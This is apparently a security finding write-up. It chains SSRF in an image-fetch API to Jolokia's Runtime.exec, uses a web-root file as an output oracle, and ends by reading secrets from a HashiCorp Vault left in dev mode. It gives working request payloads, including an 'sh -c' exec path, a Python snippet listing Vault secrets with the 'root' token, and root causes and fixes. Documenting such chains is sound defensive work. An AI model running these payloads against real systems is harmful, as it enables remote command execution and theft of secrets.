# SSRF → Jolokia `Runtime.exec` → webroot oracle → Vault `-dev`

**Class:** SSRF · JMX  
**Stack:** image-fetch API, Jolokia, HashiCorp Vault  
**Auth required:** static API key (public JS bundle — same class as 08)  
**Impact:** OS command on an internal JVM; Vault secrets if the server is `-dev`

## Summary

The fetch API took a URL and retrieved it with no host allowlist. Internal HTTP included Jolokia. `GET /jolokia/exec/java.lang:type=Runtime/exec/...` is `Runtime.exec`. The call returns a PID, not stdout.

HTTPS egress from that host was blocked. The host also served HTTP on 80. Write the output under the docroot, then use the *original* SSRF to GET `http://<jolokia-host>/out.txt`. Vault on the same network was `-dev` (root token = `root`). Talk to it from the box, write the result next to `out.txt`, read it the same way.

The oracle is the finding. `Runtime.exec` alone does not get the data out.

## Chain

**1. SSRF → Jolokia**

```
POST /<image-fetch>
X-API-Key: <from bundle>
{"url": "http://<jolokia-host>:8080/jolokia/version"}
→ agent + protocol in the body
```

**2. `exec` with a JSON array**

Jolokia takes the arguments in the path. A single string is not a shell. The working form is an argv array, still wrapped in the fetch SSRF:

```
POST /<image-fetch>
{"url": "http://<jolokia-host>:8080/jolokia/exec/java.lang:type=Runtime/exec/[\"sh\",\"-c\",\"id > /var/www/html/out.txt\"]"}
```

Response: a PID. The fetcher never sees stdout.

**3. Read stdout via the same SSRF**

```
POST /<image-fetch>
{"url": "http://<jolokia-host>/out.txt"}
→ uid=...
```

No outbound connection from the JVM. The fetcher already allowed to reach that host.

**4. Vault `-dev` from inside the host**

Health via SSRF: unsealed, adjacent host. Python on the *compromised* host calls Vault on the internal network (not internet egress), writes the body under the docroot, SSRF reads it:

```python
import urllib.request, json
req = urllib.request.Request(
    "http://<vault-host>:8200/v1/secret/",
    headers={"X-Vault-Token": "root"},
    method="LIST",
)
print(json.load(urllib.request.urlopen(req)))
```

`vault server -dev` sets the root token to the string `root`.

## Root cause

- Fetch with no RFC1918 / loopback block.
- Jolokia in production with the `Runtime` MBean exposed.
- Writable docroot on the same host as JMX, and the fetcher can hit port 80.
- Vault left in `-dev`.

Blocked HTTPS egress does not close a write-local / read-via-SSRF channel.

## Fix

- Allowlist fetch destinations. Deny RFC1918, loopback, link-local, metadata.
- Do not ship Jolokia. If it must exist: localhost bind, auth, MBean allowlist without `java.lang:type=Runtime`.
- JMX hosts without a writable web root. Fetcher must not reach that port 80.
- `operator init`, real root token, Vault unreachable from app pods.
